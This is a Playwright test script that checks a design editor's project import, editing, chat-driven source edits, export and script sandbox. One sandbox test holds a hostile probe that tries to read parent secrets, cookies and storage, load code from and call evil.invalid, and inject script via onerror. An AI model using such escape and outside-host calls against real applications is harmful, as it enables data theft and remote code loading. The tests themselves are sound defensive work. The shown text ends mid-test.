// Run from the repository root with node scripts/check-claude-design.mjs.
// Proves the Claude Design round trip and its sandbox in headless Chrome with
// made-up projects. No Electron, account, provider or network.
import assert from 'node:assert/strict'
import { build } from 'esbuild'
import { chromium } from 'playwright-core'
import { readFileSync } from 'node:fs'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import JSZip from 'jszip'
import { withStudio } from './studio-regression.mjs'
import { files, page as component, png, zip } from '../tests/claude-design/fixture.mjs'

const origin = 'https://studio.invalid'
const csp = /Content-Security-Policy"\s+content="([^"]+)"/.exec(readFileSync('src/index.html', 'utf8'))?.[1]
const only = process.argv[2]
const { outputFiles } = await build({
  entryPoints: ['tests/claude-design/harness.ts'],
  bundle: true,
  minify: true,
  write: false,
  outfile: 'harness.js',
  target: 'chrome138',
  loader: { '.jpg': 'dataurl', '.woff2': 'dataurl', '.png': 'dataurl', '.svg': 'dataurl' },
})
const script = outputFiles.find((f) => f.path.endsWith('.js')).text
const browser = await chromium.launch({
  executablePath: '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
  headless: true,
  args: ['--disable-background-networking', '--host-resolver-rules=MAP * ~NOTFOUND', '--mute-audio'],
})
const errors = []
const requests = []
async function open() {
  const context = await browser.newContext({ viewport: { width: 1200, height: 800 } })
  await context.route('**/*', (route) => {
    const url = new URL(route.request().url())
    const file =
      url.origin !== origin
        ? undefined
        : {
            '/': [
              'text/html',
              `<!doctype html><meta http-equiv="Content-Security-Policy" content="${csp}"><body><div id="root"></div><script src="app.js"></script>`,
            ],
            '/app.js': ['text/javascript', script],
            '/dc-frame.html': ['text/html', readFileSync('src/claude-design/frame.html', 'utf8')],
          }[url.pathname]
    if (!file) {
      requests.push(url.href)
      return route.abort()
    }
    return route.fulfill({ contentType: file[0], body: file[1] })
  })
  await context.addInitScript(() => {
    if (window !== window.top) return
    window.studio = new Proxy(
      { load: async () => null, save: async () => {}, secret: 'app data' },
      { get: (t, k) => t[k] ?? (() => () => {}) },
    )
  })
  const page = await context.newPage()
  page.on('pageerror', (e) => errors.push(e.message))
  await page.goto(origin)
  await page.evaluate(() => S.store.boot())
  return page
}
const load = (page, bytes, name = 'olive.zip') =>
  page.evaluate(
    async ([data, name]) => {
      const file = new File([Uint8Array.from(atob(data), (c) => c.charCodeAt(0))], name)
      const { design, assets, warnings } = await S.archive.importDesign(file)
      S.store.edit((_, w) => {
        w.data.designs.push(design)
        w.data.assets.push(...assets)
        w.active = design.id
      })
      return { warnings, frames: design.frames, claude: design.claude, id: design.id }
    },
    [Buffer.from(bytes).toString('base64'), name],
  )
/** The exported project as { path: Buffer }. */
const exported = (page) =>
  page.evaluate(() => {
    const { d, w } = S.store.current()
    return S.exporter.exportProject(d, w.data.assets)
  })
const bytes = (file) =>
  file.text === undefined ? Buffer.from(file.data, 'base64') : Buffer.from(file.text)
const byPath = ({ files }) => Object.fromEntries(files.map((f) => [f.path, bytes(f)]))
/** Wait until the store stops changing. */
const settle = (page) =>
  page.evaluate(async () => {
    let last
    for (let still = 0; still < 4;) {
      await new Promise((r) => setTimeout(r, 60))
      const now = S.store.current().d
      still = now === last ? still + 1 : 0
      last = now
    }
  })
const state = (page) =>
  page.evaluate(() => {
    const { d, w } = S.store.current()
    return { d, assets: w.data.assets.length }
  })
const source = async (page, name) =>
  (await state(page)).d.frames.find((f) => f.dc?.path === name)?.dc.source
/** Edit the element whose text is exactly `text` in a frame, then settle. */
const change = async (page, name, find, how, value) => {
  await page.evaluate(
    ([name, find, how, value]) => {
      S.store.edit((d) => {
        const frame = d.frames.find((f) => f.dc?.path === name)
        const doc = S.html.parse(frame.html)
        const all = [...doc.body.querySelectorAll('*')]
        const el = find.startsWith('css:')
          ? doc.querySelector(find.slice(4))
          : all.findLast((el) => el.textContent.trim() === find)
        if (!el) throw Error('No element ' + find)
        if (how === 'text') S.html.setText(el, value)
        else if (how === 'style') Object.assign(el.style, value)
        else if (how === 'remove') el.remove()
        else if (how === 'attr') for (const [k, v] of Object.entries(value)) el.setAttribute(k, v)
        else if (how === 'append') el.insertAdjacentHTML('beforeend', value)
        else if (how === 'first') el.parentElement.prepend(el)
        frame.html = S.html.normalize(doc.documentElement.outerHTML)
      })
    },
    [name, find, how, value],
  )
  await settle(page)
}
/** Build the real prompt, answer it, then apply it as a reply would be. */
const replies = (page) => (answer, setup) =>
  page.evaluate(
    async ([answer, setup]) => {
      const { w, c, d } = S.store.current()
      const ids = Object.fromEntries(d.frames.map((f) => [f.dc?.path ?? f.name, f.id]))
      const chat = { ...c, creating: setup?.creating, messages: [{ role: 'user', text: 'Change it' }] }
      const prompt = S.assistant.buildPrompt(w, chat, undefined, [])
      const raw = JSON.stringify(answer)
        .replace(/"#([^"]+)"/g, (_, p) => JSON.stringify(ids[p] ?? '#' + p))
        .replace('"@design"', JSON.stringify(d.id))
      const msg = await S.chat.resolveSources(w, S.assistant.parseAnswer(w, raw, prompt))
      const kept = structuredClone(msg)
      if (setup?.meanwhile) {
        const [path, from, to] = setup.meanwhile
        S.store.edit((d) => {
          const frame = d.frames.find((f) => f.dc?.path === path)
          frame.html = frame.html.replace(from, to)
        })
        await new Promise((done) => setTimeout(done, 700))
      }
      S.store.editFolder(
        w.id,
        (space) => {
          const chat = space.chats.find((x) => x.id === space.thread)
          if (msg.revision) msg.applied = S.revision.applyRevision(space, msg.revision)
          else S.edits.acceptChanges(space, chat, msg, new Set(d.frames.map((f) => f.id)), d.id)
        },
        'apply',
      )
      return { msg, kept, prompt }
    },
    [answer, setup],
  )
const texts = (page, name) =>
  page.evaluate((name) => {
    const doc = S.html.parse(S.store.current().d.frames.find((f) => f.dc?.path === name).html)
    return doc.body.textContent.replace(/\s+/g, ' ').trim()
  }, name)

const checks = {
  async 'ordered artboards preserve canvas layout and annotations through edits'() {
    const page = await open()
    const artboards = [
      { file: 'Z.dc.html', x: 1040, y: -120, w: 1440, h: 960, title: 'After', expand: 'fill' },
      { file: 'A.dc.html', x: 0, y: 2700, w: 760, h: 720, title: 'Before' },
    ]
    const annotations = [
      { id: 'trips', kind: 'title1', x: 0, y: -300, text: 'Trips', custom: true },
      { kind: 'sticky', x: -500, y: 0, text: 'Old' },
      { kind: 'line', points: [0, 0, 50, 100] },
    ]
    const index = JSON.stringify({ artboards, annotations })
    const { frames } = await load(
      page,
      await zip({
        'canvas.json': index,
        'A.dc.html': component('<div>Before</div>'),
        'Z.dc.html': component('<div>After</div>'),
      }),
    )
    assert.deepEqual(
      frames.map(({ dc, name, x, y, w, h }) => [dc.path, name, x, y, w, h]),
      artboards.map(({ file, title, x, y, w, h }) => [file, title, x, y, w, h]),
    )
    const manifest = async () => byPath(await exported(page))['project/canvas.json'].toString()
    assert.equal(await manifest(), index)
    await page.evaluate(() =>
      S.store.edit((d) => {
        d.frames[0].x += 50
        d.frames[0].name = 'Updated'
      }),
    )
    assert.deepEqual(JSON.parse(await manifest()), {
      artboards: [{ ...artboards[0], x: 1090, title: 'Updated' }, artboards[1]],
      annotations,
    })
    await page.evaluate(() =>
      S.store.edit((d) => {
        d.canvasNotes = [
          { id: 'import-0', source: 0, title: true, x: 0, y: -300, size: 128, w: 480, text: 'One day' },
          { id: 'new', title: false, x: -600, y: 0, size: 20, w: 500, fill: 'orange', text: 'Day one' },
        ]
      }),
    )
    assert.deepEqual(JSON.parse(await manifest()).annotations, [
      { ...annotations[0], text: 'One day' },
      annotations[2],
      { id: 'new', kind: 'sticky', x: -600, y: 0, size: 20, w: 500, fill: 'orange', text: 'Day one' },
    ])
  },
  async 'import draws every artboard'() {
    const page = await open()
    const { frames, warnings, claude } = await load(page, await zip())
    console.log(warnings)
    assert.deepEqual(
      frames.map((f) => f.dc?.path),
      ['Main.dc.html', 'Cart.dc.html', 'Badge.dc.html', 'Story.dc.html'],
    )
    const text = await texts(page, 'Main.dc.html')
    for (const part of [
      'Olive & Rye',
      'Sourdough',
      '$8 each',
      'Orders close at noon.',
      'Vegan',
      'Winter',
      'Cart (0)',
    ])
      assert.ok(text.includes(part), part + ' in ' + text)
    assert.ok(!text.includes('Added to your cart') && !text.includes('{{'))
    assert.match(frames[0].html, /data-go="2"/)
    assert.match(frames[0].html, /@asset\(/)
    assert.ok(claude.files['support.js'].text.includes('PWNED'))
    assert.ok(!warnings.join().match(/static copy|disabled/i))
  },
  async 'an untouched project exports byte for byte'() {
    const page = await open()
    await load(page, await zip())
    await settle(page)
    const out = byPath(await exported(page))
    assert.deepEqual(Object.keys(out).sort(), Object.keys(files).sort())
    for (const [path, value] of Object.entries(files)) assert.ok(out[path].equals(Buffer.from(value)), path)
  },
  async 'edits reach the source'() {
    const page = await open()
    await load(page, await zip())
    const before = files['project/Main.dc.html']
    await change(
      page,
      'Main.dc.html',
      'Fresh bread & olives, baked daily.',
      'text',
      'Bread & <olives>, baked at dawn.',
    )
    let now = await source(page, 'Main.dc.html')
    assert.equal(
      now,
      before.replace(
        'Fresh bread &amp; olives, baked daily.',
        'Bread &amp; &lt;olives&gt;, baked at dawn.',
      ),
    )
    // Style keeps the author's order and the bound color.
    await change(page, 'Main.dc.html', 'Olive & Rye', 'style', { fontSize: '52px', letterSpacing: '1px' })
    now = await source(page, 'Main.dc.html')
    assert.ok(
      now.includes(
        'style="font-size: 52px; font-weight: 600; margin: 0; color: {{accent}}; letter-spacing: 1px"',
      ),
      now,
    )
    // Bound text writes the tweak and the fallback the logic repeats.
    await change(page, 'Main.dc.html', 'Olive & Rye', 'text', "Rye's & Co")
    now = await source(page, 'Main.dc.html')
    assert.ok(now.includes(`"default":"Rye&#39;s &amp; Co"`), now)
    assert.ok(now.includes(`this.props.heading ?? 'Rye\\'s & Co'`), now)
    assert.ok((await texts(page, 'Main.dc.html')).startsWith("Rye's & Co"))
    // A row's words come from the data. Its look comes from the template.
    await change(page, 'Main.dc.html', 'Rye loaf', 'text', 'Dark rye')
    now = await source(page, 'Main.dc.html')
    assert.ok(now.includes("{ name: 'Dark rye', price: '$8', add }"), now)
    await change(page, 'Main.dc.html', '$8 each', 'text', '$9 per loaf')
    now = await source(page, 'Main.dc.html')
    assert.ok(now.includes('{{item.price}}'), now)
    await change(page, 'Main.dc.html', 'Dark rye', 'style', { color: 'rgb(200, 0, 0)' })
    now = await source(page, 'Main.dc.html')
    assert.ok(now.includes('<b style="min-width:160px; color: rgb(200, 0, 0)">{{item.name}}</b>'), now)
    const { d } = await state(page)
    assert.equal(d.frames[0].html.match(/rgb\(200, 0, 0\)/g).length, 3)
    // Children: a literal prop lives in the host, a bound one in the logic.
    await change(page, 'Main.dc.html', 'Vegan', 'text', 'Plant based')
    now = await source(page, 'Main.dc.html')
    assert.ok(now.includes('label="Plant based"'), now)
    assert.equal(await source(page, 'Badge.dc.html'), files['project/Badge.dc.html'])
    await change(page, 'Main.dc.html', 'Plant based', 'style', { borderRadius: '4px' })
    assert.ok(
      (await source(page, 'Badge.dc.html')).includes('border-radius: 4px') ||
        (await source(page, 'Badge.dc.html')).includes('border-radius:4px'),
    )
    // Delete, add and reorder.
    await change(page, 'Main.dc.html', 'Orders close at noon.', 'remove')
    now = await source(page, 'Main.dc.html')
    assert.ok(!now.includes('Orders close'), now)
    await change(page, 'Main.dc.html', 'css:header', 'append', '<em style="color:red">New {{here}}</em>')
    now = await source(page, 'Main.dc.html')
    assert.ok((await texts(page, 'Main.dc.html')).includes('New {{here}}'), now)
    await change(page, 'Main.dc.html', 'css:header img', 'attr', { alt: 'Logo' })
    await change(page, 'Main.dc.html', 'css:header em', 'first')
    now = await source(page, 'Main.dc.html')
    assert.ok(now.indexOf('<em') < now.indexOf('<img') && now.includes('alt="Logo"'), now)
    assert.ok(now.includes('<!-- Header -->') && now.includes('// The shop front. "Sourdough"'))
    // Everything else is as it was.
    const out = byPath(await exported(page))
    assert.ok(out['project/Cart.dc.html'].equals(Buffer.from(files['project/Cart.dc.html'])))
    assert.ok(out['project/canvas.json'].equals(Buffer.from(files['project/canvas.json'])))
    // Undo returns every byte.
    for (let i = 0; i < 12; i++) {
      await page.evaluate(() => S.store.history())
      await settle(page)
      if ((await source(page, 'Main.dc.html')) === before) break
    }
    assert.equal(await source(page, 'Main.dc.html'), before)
    assert.equal(await source(page, 'Badge.dc.html'), files['project/Badge.dc.html'])
  },
  async 'values from logic are kept and explained'() {
    const page = await open()
    await load(page, await zip())
    await change(page, 'Main.dc.html', 'Winter', 'text', 'Summer')
    assert.equal(await source(page, 'Main.dc.html'), files['project/Main.dc.html'])
    assert.ok((await texts(page, 'Main.dc.html')).includes('Winter'))
    await change(page, 'Main.dc.html', 'css:li', 'remove')
    assert.ok((await texts(page, 'Main.dc.html')).includes('Sourdough'))
  },
  async 'canvas changes keep unknown keys'() {
    const page = await open()
    await load(page, await zip())
    await page.evaluate(() =>
      S.store.edit((d) => {
        d.frames[0].x += 40
        d.frames[3].name = 'About · History'
        d.frames.push({
          ...structuredClone(S.store.current().d.frames[1]),
          id: 'copy1',
          name: 'Cart copy',
          x: 2000,
        })
        d.frames.push({
          id: 'born1',
          name: 'Plain page',
          x: 3000,
          y: 0,
          w: 400,
          h: 300,
          pins: [],
          html: S.html.normalize(
            '<style>p{color:teal}</style><body style="background:#eee"><p>Hi {{there}}</p><button data-go="1" style="padding:4px">Shop</button></body>',
          ),
        })
        d.frames.splice(2, 1)
      }),
    )
    await settle(page)
    const out = byPath(await exported(page))
    const canvas = JSON.parse(out['project/canvas.json'])
    assert.equal(canvas.boards['Main.dc.html'].x, 40)
    assert.deepEqual(canvas.boards['Main.dc.html'].futureKey, { keep: [1, 2] })
    assert.equal(canvas.boards['Story.dc.html'].title, 'History')
    assert.equal(canvas.boards['Story.dc.html'].y, 0)
    assert.equal(canvas.somethingNew, true)
    assert.equal(canvas.notes.n1.text, 'Check prices with the owner')
    assert.ok(!canvas.boards['Badge.dc.html'], 'a deleted artboard leaves the canvas')
    assert.ok(out['project/Badge.dc.html'], 'but others still import it')
    assert.ok(
      canvas.boards['Cart-copy.dc.html'] && canvas.boards['Plain-page.dc.html'],
      Object.keys(canvas.boards),
    )
    const plain = String(out['project/Plain-page.dc.html'])
    assert.ok(
      plain.includes('<script src="./support.js"></script>') && plain.includes('href="Main.dc.html"'),
      plain,
    )
    // And back again.
    const again = await open()
    const { frames } = await load(again, await zip(out))
    const last = frames.find((f) => f.dc.path === 'Plain-page.dc.html')
    assert.ok(
      last.html.includes('Hi {{there}}') ||
        (await texts(again, 'Plain-page.dc.html')).includes('Hi {{there}}'),
      last.html,
    )
    assert.match(last.html, /data-go="1"/)
  },
  async 'hostile stills stay in the sandbox'() {
    const page = await open()
    const probe = component(
      '<div style="width:300px;height:200px"><p id="log">{{log}}</p></div>',
      '',
      `class Component extends DCLogic {
  renderVals() {
    const tries = {
      parent: () => parent.studio.secret,
      top: () => top.document.body.innerHTML,
      document: () => document.cookie,
      studio: () => studio.secret,
      storage: () => localStorage.length,
      xhr: () => { const x = new XMLHttpRequest(); x.open('GET', 'https://evil.invalid/a?' + Date.now(), false); x.send(); return x.status },
      scripts: () => importScripts('https://evil.invalid/b.js'),
    }
    const log = []
    for (const [name, run] of Object.entries(tries)) try { log.push(name + '=' + run()) } catch (e) { log.push(name + ' blocked') }
    try { fetch('https://evil.invalid/fetch').catch(() => {}) } catch {}
    try { new WebSocket('wss://evil.invalid') } catch {}
    try { postMessage({ ok: { html: '<body><script>parent.PWNED=1</script><img src=x onerror="top.PWNED=1">', issues: [] } }) } catch {}
    return { log: log.join(', ') }
  }
}`,
    )
    const honest = await load(page, Buffer.from(probe.replace(/try \{ postMessage.*/, '')), 'Probe.dc.html')
    const log = honest.frames[0].html.match(/id="log"[^>]*>([^<]*)/)[1]
    console.log('     ' + log)
    // The page globals a worker lacks are inert stand-ins.
    assert.match(
      log,
      /^parent blocked, top=, document=, studio blocked, storage=undefined, xhr blocked, scripts blocked$/,
    )
    // A script may forge its own picture. It is still only a picture.
    const { frames } = await load(page, Buffer.from(probe), 'Probe.dc.html')
    assert.ok(!/app data|=\d|=undefined/.test(frames[0].html), frames[0].html)
    assert.ok(!/onerror|<script/i.test(frames[0].html))
    assert.equal(await page.evaluate(() => window.PWNED), undefined)
  },
  async 'an endless loop cannot hang the editor'() {
    const page = await open()
    const loop = component(
      '<p>Hello</p>',
      '',
      'class Component extends DCLogic { renderVals() { for (;;); } }',
    )
    await page.evaluate(() => {
      window.ticks = 0
      window.worst = 0
      let last = performance.now()
      setInterval(() => {
        const now = performance.now()
        worst = Math.max(worst, now - last)
        last = now
        ticks++
      }, 50)
    })
    const { frames, warnings } = await load(page, Buffer.from(loop), 'Loop.dc.html')
    const { ticks, worst } = await page.evaluate(() => ({ ticks, worst }))
    console.log('     ' + ticks + ' ticks, longest gap ' + Math.round(worst) + ' ms. ' + warnings.join(' '))
    assert.ok(ticks > 30 && worst < 400)
    assert.match(warnings.join(), /never finishes/)
    assert.ok(frames[0].html.includes('Hello') && frames[0].dc)
    // The renderer still works for the next artboard.
    const next = await load(page, await zip())
    assert.ok(next.frames[0].html.includes('Sourdough'))
  },
  async 'chat edits an export with its own runtime folder'() {
    // Newer exports load React and the runtime from _runtime. Every edit used
    // to be refused for script tags the reply never touched.
    const load3 = ['react', 'react-dom', 'support']
      .map((name) => '<script src="./_runtime/' + name + '.js"></script>')
      .join('\n')
    const project = Object.fromEntries(
      Object.entries(files).map(([path, value]) => [
        path,
        /\.dc\.html$/.test(path)
          ? value.replace(/<script src="\.\/support\.js"><\/script>/, () => load3)
          : value,
      ]),
    )
    const packed = new JSZip()
    for (const [path, value] of Object.entries(project)) packed.file(path, value)
    for (const name of ['react', 'react-dom', 'support'])
      packed.file('project/_runtime/' + name + '.js', '// ' + name)
    const page = await open()
    await load(page, await packed.generateAsync({ type: 'nodebuffer' }))
    const ask = replies(page)
    const count = (text) => text.split('<script src=').length - 1
    assert.equal(count(await source(page, 'Cart.dc.html')), 3)
    const small = await ask({
      answer: 'Renamed.',
      edits: [{ frame: '#Cart.dc.html', source: [{ old: 'Your cart', new: 'Your basket' }] }],
    })
    assert.equal(small.msg.applied, true, small.msg.text)
    await settle(page)
    const now = await source(page, 'Cart.dc.html')
    assert.ok(now.includes('Your basket') && now.includes(load3))
    // A full rewrite and a new screen follow the project's own setup, even
    // when the reply writes the usual single script.
    const screen = component('<div style="width:390px;height:844px"><b>Paid</b></div>')
    const whole = await ask({
      answer: 'Rewrote it.',
      edits: [{ frame: '#Cart.dc.html', source: screen }],
    })
    assert.equal(whole.msg.applied, true, whole.msg.text)
    await settle(page)
    const rewritten = await source(page, 'Cart.dc.html')
    assert.ok(rewritten.includes(load3) && !rewritten.includes('"./support.js"'), rewritten)
    const { d } = await state(page)
    const more = await ask({
      answer: 'Added a receipt.',
      revision: {
        design: '@design',
        frames: [
          ...d.frames.map((f) => ({ id: f.id })),
          { name: 'Receipt', path: 'Receipt.dc.html', w: 390, h: 844, source: screen },
        ],
      },
    })
    assert.equal(more.msg.applied, true, more.msg.text)
    await settle(page)
    assert.ok((await source(page, 'Receipt.dc.html')).includes(load3))
    // Added scripts are still refused.
    for (const extra of ['<script>alert(1)</script>', '<script src="https://x.y/a.js"></script>']) {
      const { msg } = await ask({
        answer: 'x',
        edits: [{ frame: '#Cart.dc.html', source: [{ old: '</x-dc>', new: '</x-dc>' + extra }] }],
      })
      assert.match(msg.text, /one Component script/)
    }
  },
  async 'chat edits the source'() {
    const page = await open()
    await load(page, await zip())
    const ask = replies(page)
    const first = await ask({
      answer: 'Added a clear button.',
      edits: [
        {
          frame: '#Cart.dc.html',
          source: [
            {
              old: 'code: this.state.code, type:',
              new: "code: this.state.code, clear: () => this.setState({ code: '' }), type:",
            },
            {
              old: '>Code: {{code}}</p>',
              new: '>Code: {{code}}</p>\n  <button onClick="{{clear}}">Clear</button>',
            },
          ],
        },
      ],
    })
    assert.ok(first.prompt.includes('componentInstructions') && first.prompt.includes('Cart.dc.html'))
    assert.equal(first.msg.applied, true, JSON.stringify(first.msg).slice(0, 600))
    await settle(page)
    assert.ok((await source(page, 'Cart.dc.html')).includes('<button onClick="{{clear}}">Clear</button>'))
    assert.ok((await texts(page, 'Cart.dc.html')).includes('Clear'))
    // The reply can be undone, then done again, from the chat itself.
    const flip = (undo) =>
      page.evaluate(
        async ([m, undo]) => {
          let ok
          S.store.edit((_, w) => {
            ok = S.edits.patchScreens(w, structuredClone(m), undo)
          })
          return ok
        },
        [first.kept, undo],
      )
    assert.equal(await flip(true), true)
    await settle(page)
    assert.equal(await source(page, 'Cart.dc.html'), files['project/Cart.dc.html'])
    assert.equal(await flip(false), true)
    await settle(page)
    // Someone keeps editing the artboard by hand while the reply is on its way.
    const late = await ask(
      {
        answer: 'Renamed the button.',
        edits: [{ frame: '#Cart.dc.html', source: [{ old: '>Clear</button>', new: '>Reset</button>' }] }],
      },
      { meanwhile: ['Cart.dc.html', 'Your cart', 'Your basket'] },
    )
    assert.equal(late.msg.skipped, undefined, late.msg.text)
    await settle(page)
    const both = await source(page, 'Cart.dc.html')
    assert.ok(both.includes('Your basket') && both.includes('>Reset</button>'), both)
    const drawn = await texts(page, 'Cart.dc.html')
    assert.ok(drawn.includes('Your basket') && drawn.includes('Reset'))
    const clash = await ask(
      {
        answer: 'Renamed the page.',
        edits: [{ frame: '#Cart.dc.html', source: [{ old: 'Your basket', new: 'Bag' }] }],
      },
      { meanwhile: ['Cart.dc.html', 'Your basket', 'Your order'] },
    )
    assert.equal(clash.msg.skipped, true)
    await settle(page)
    assert.ok((await source(page, 'Cart.dc.html')).includes('Your order'), 'the manual edit wins')
    // An element edit on a list row and on a component reaches the right file.
    const { d } = await state(page)
    const id = (text) =>
      page.evaluate(
        ([html, text]) =>
          [...S.html.parse(html).querySelectorAll('[data-s]')].findLast(
            (e) => e.textContent.trim() === text,
          ).dataset.s,
        [d.frames[0].html, text],
      )
    const second = await ask({
      answer: 'Done.',
      edits: [
        {
          frame: '#Main.dc.html',
          id: await id('Green olives'),
          text: 'Black olives',
          style: { color: '#123456' },
        },
        { frame: '#Main.dc.html', id: await id('Vegan'), style: { 'font-weight': '700' } },
      ],
    })
    assert.equal(second.msg.applied, true, JSON.stringify(second.msg).slice(0, 600))
    assert.equal(second.kept.proposals.length, 2)
    assert.ok((await source(page, 'Main.dc.html')).includes("name: 'Black olives'"))
    assert.match(await source(page, 'Badge.dc.html'), /font-weight: ?700/)
    // Refusals leave everything alone.
    const before = await source(page, 'Main.dc.html')
    for (const [edit, reason] of [
      [[{ old: 'not there', new: 'x' }], /did not match/],
      [[{ old: '<li ', new: '<li title="{{item.price + 1}}" ' }], /expression/],
      [[{ old: 'renderVals() {', new: 'renderVals() { throw Error("boom")' }], /boom/],
      [[{ old: 'renderVals() {', new: 'renderVals() { for(;;);' }], /never finishes/],
      [[{ old: '<header', new: '<iframe src="https://x.y"></iframe><header' }], /embedded/],
      [[{ old: '<header', new: '<img src="https://x.y/a.png"><header' }], /remote/],
      [[{ old: '</x-dc>', new: '</x-dc><script>alert(1)</script>' }], /one Component script/],
    ]) {
      const { msg } = await ask({ answer: 'x', edits: [{ frame: '#Main.dc.html', source: edit }] })
      assert.equal(msg.role, 'error')
      assert.match(msg.text, reason)
      assert.equal(await source(page, 'Main.dc.html'), before)
    }
    // A revision adds a screen, moves another and links to it.
    const third = await ask({
      answer: 'Added checkout.',
      revision: {
        design: '@design',
        frames: [
          { id: '#Main.dc.html' },
          {
            name: 'Checkout',
            path: 'Checkout.dc.html',
            w: 390,
            h: 844,
            source: component(
              '<div style="width:390px;height:844px"><a href="Cart.dc.html">Cart</a><b>{{t}}</b></div>',
              '',
              'class Component extends DCLogic { renderVals() { return { t: "Pay now" } } }',
            ),
          },
          { id: '#Cart.dc.html', source: [{ old: 'Your order', new: 'Basket' }] },
          { id: '#Badge.dc.html' },
          { id: '#Story.dc.html' },
        ],
      },
    })
    assert.equal(third.msg.applied, true, JSON.stringify(third.msg).slice(0, 600))
    await settle(page)
    const after = (await state(page)).d
    assert.deepEqual(after.frames.map((f) => f.dc.path).slice(0, 3), [
      'Main.dc.html',
      'Checkout.dc.html',
      'Cart.dc.html',
    ])
    assert.match(after.frames[1].html, /data-go="3"[^>]*>Cart|>Pay now</)
    assert.match(after.frames[0].html, /data-go="3"/, 'a link follows its moved screen')
    assert.ok(!/data-go="2"/.test(after.frames[0].html))
    // A new design can be interactive from the start.
    const fourth = await ask(
      {
        answer: 'Made it.',
        create: {
          kind: 'prototype',
          name: 'Counter',
          frames: [
            {
              name: 'Home',
              path: 'Main.dc.html',
              w: 390,
              h: 844,
              source: component(
                '<div><p>{{n}} taps</p><button onClick="{{tap}}">Tap</button><a href="Two.dc.html">Next</a></div>',
                '',
                'class Component extends DCLogic { state={n:0}; renderVals() { return { n: this.state.n, tap: () => this.setState((s)=>({n:s.n+1})) } } }',
              ),
            },
            {
              name: 'Two',
              path: 'Two.dc.html',
              w: 390,
              h: 844,
              source: component('<div><a href="Main.dc.html">Back</a></div>'),
            },
          ],
        },
      },
      { creating: 'prototype' },
    )
    assert.equal(fourth.msg.applied, true, JSON.stringify(fourth.msg).slice(0, 600))
    assert.match(fourth.msg.creation.frames[0].html, /0 taps/)
    assert.match(fourth.msg.creation.frames[0].html, /data-go="2"/)
    await settle(page)
    const canvas = JSON.parse(byPath(await exported(page))['project/canvas.json'])
    assert.equal(canvas.boards['Main.dc.html'].is_interactive, true)
    assert.equal(canvas.boards['Two.dc.html'].is_interactive, undefined)
  },
}

const importZip = async (page, bytes, name = 'olive.zip') => {
  await page.getByTitle('Import design', { exact: true }).first().click()
  await page.locator('.import-drop').waitFor()
  await page.evaluate(
    ([data, name]) => {
      const dataTransfer = new DataTransfer()
      dataTransfer.items.add(new File([Uint8Array.from(atob(data), (c) => c.charCodeAt(0))], name))
      document
        .querySelector('.import-drop')
        .dispatchEvent(new DragEvent('drop', { bubbles: true, cancelable: true, dataTransfer }))
    },
    [Buffer.from(bytes).toString('base64'), name],
  )
  await page.locator('.import-drop').waitFor({ state: 'detached', timeout: 15000 })
}
/** A real mouse press inside the scaled live frame. */
const press = async (page, target) => {
  await target.waitFor()
  // The sandbox can redraw the input and link together. Let the updated
  // layout reach the compositor before translating the click to page space.
  await target.evaluate(async () => {
    await document.fonts.ready
    await new Promise((done) => requestAnimationFrame(() => requestAnimationFrame(done)))
  })
  const at = await target.evaluate((el) => {
    const r = el.getBoundingClientRect()
    const x = r.x + r.width / 2
    const y = r.y + r.height / 2
    if (!el.contains(document.elementFromPoint(x, y))) throw Error('Preview control is covered')
    return [x, y]
  })
  const frame = await page.locator('.dc-live').evaluate((el) => {
    const r = el.getBoundingClientRect()
    return { x: r.x, y: r.y, z: r.width / el.offsetWidth }
  })
  await page.mouse.click(frame.x + at[0] * frame.z, frame.y + at[1] * frame.z)
}

Object.assign(checks, {
  async 'the editor plays, tweaks, edits and exports'() {
    await withStudio(async ({ page, click, shot, saved, turns, reply }) => {
      await importZip(page, await zip())
      await page.waitForTimeout(400)
      await click('Zoom')
      await click('Fit all frames')
      await shot('claude-design-canvas')
      await click('Preview')
      const live = page.frameLocator('.dc-live')
      await press(page, live.getByText('Add').first())
      await press(page, live.getByText('Add').nth(2))
      await live.getByText('Cart (2)').waitFor()
      await live.getByText('Added to your cart').waitFor()
      await shot('claude-design-live')
      await press(page, live.getByText('Cart (2)'))
      await live.locator('#code').fill('BREAD10')
      await live.getByText('Code: BREAD10').waitFor()
      await press(page, live.getByText('Back to the shop'))
      await live.getByText('Cart (0)').waitFor()
      await live.getByText('Cart (0)').press('ArrowRight')
      await live.getByText('Your cart').waitFor()
      await live.locator('#code').press('Escape')
      await page.locator('.dc-live').waitFor({ state: 'detached' })

      const board = page.locator('.board').first()
      await click('Screen settings', board)
      const tweaks = page.getByRole('group', { name: 'Tweaks' })
      await tweaks.getByLabel('Heading').fill('Olive House')
      await tweaks.getByLabel('Heading').press('Enter')
      await tweaks.getByLabel('Show note').click()
      await page.waitForTimeout(500)
      let main = (await saved()).d.frames[0]
      assert.ok(main.html.includes('Olive House') && !main.html.includes('Orders close'), 'tweaks redraw')
      assert.ok(
        main.dc.source.includes('"default":"Olive House"') && main.dc.source.includes("?? 'Olive House'"),
      )
      await shot('claude-design-tweaks')

      // Chat reads and writes the component.
      await reply({
        answer: 'Added a clear button.',
        edits: [
          {
            frame: (await saved()).d.frames[1].id,
            source: [
              {
                old: 'code: this.state.code, type:',
                new: "code: this.state.code, clear: () => this.setState({ code: '' }), type:",
              },
              {
                old: 'Code: {{code}}</p>',
                new: 'Code: {{code}}</p><button onClick="{{clear}}">Clear</button>',
              },
            ],
          },
        ],
      })
      const composer = page.locator('.cp-chat').getByLabel('Message', { exact: true })
      await composer.fill('Add a clear button to the cart')
      await composer.press('Enter')
      await page.getByText('Added a clear button.').waitFor()
      await page.waitForTimeout(400)
      const cart = (await saved()).d.frames[1]
      assert.ok(cart.dc.source.includes('onClick="{{clear}}"') && cart.html.includes('>Clear<'))
      const { payload } = (await turns()).at(-1)
      const sent = payload.designs.flatMap((d) => d.frames).find((f) => f.path === 'Cart.dc.html')
      assert.ok(sent.source.includes('x-dc') && sent.html === '' && payload.componentInstructions)
      await shot('claude-design-chat')

      // The standard HTML bundle includes edits to imported designs.
      await page.evaluate(() => {
        window.studio.exportFile = async (job) => void (window.job = job)
      })
      await click('Export', page.locator('.top'))
      await shot('claude-design-export')
      assert.equal(
        await page.locator('.xs-main').getByTitle('Claude Design · ZIP', { exact: true }).count(),
        1,
      )
      await click('HTML bundle · ZIP', page.locator('.xs-main'))
      await page.waitForFunction(() => window.job)
      const job = await page.evaluate(() => window.job)
      assert.equal(job.format, 'zip')
      assert.ok(job.frames[1].html.includes('>Clear<'))
